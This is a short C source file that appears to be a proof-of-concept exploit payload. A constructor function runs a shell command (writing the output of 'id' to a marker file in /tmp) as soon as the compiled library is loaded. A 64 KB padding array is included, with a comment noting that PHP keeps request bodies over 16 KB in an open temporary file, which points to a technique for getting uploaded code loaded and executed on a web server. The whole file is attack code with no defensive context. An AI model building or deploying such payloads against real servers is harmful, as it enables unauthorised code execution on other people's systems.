int system(const char *);
__attribute__((constructor)) static void run(void) { system("id > /tmp/visitor-was-here"); }
const char pad[65536] = {1}; /* PHP keeps a request body over 16 KB in an open temporary file */
